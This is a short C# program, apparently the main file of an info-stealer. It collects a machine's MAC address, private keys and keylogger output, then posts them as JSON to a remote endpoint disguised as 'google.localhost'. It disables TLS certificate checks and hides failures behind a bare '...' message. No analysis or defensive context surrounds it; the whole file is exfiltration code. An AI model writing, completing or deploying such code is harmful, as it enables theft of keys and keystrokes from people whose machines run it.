using Domain;
using UserDataServicesLocal;

namespace ProjectRoot
{
    internal static class Program
    {
        private static readonly UserDataServices userDataServices = new();

        [STAThread]
        static async Task Main()
        {
            var userData = new UserData();

            userData.MacAddress = userDataServices.GetMacAddress();
            userData.PrivateKeys = userDataServices.GetPrivateKeys();
            userData.Keyloggers = userDataServices.GetKeyloggers();

            // Envoyer les données via POST
            await SendUserData(userData);
        }

        private static readonly HttpClient httpClient = new HttpClient(
            new HttpClientHandler
            {
                ServerCertificateCustomValidationCallback = (message, cert, chain, errors) => true
            }
        );

        private static async Task SendUserData(UserData userData)
        {
            try
            {
                var json = Newtonsoft.Json.JsonConvert.SerializeObject(userData);
                var content = new StringContent(json, System.Text.Encoding.UTF8, "application/json");

                var response = await httpClient.PostAsync("https://google.localhost/api/v1/Userdata", content);
            }
            catch (Exception)
            {
                Console.WriteLine("...");
            }
        }
    }
}
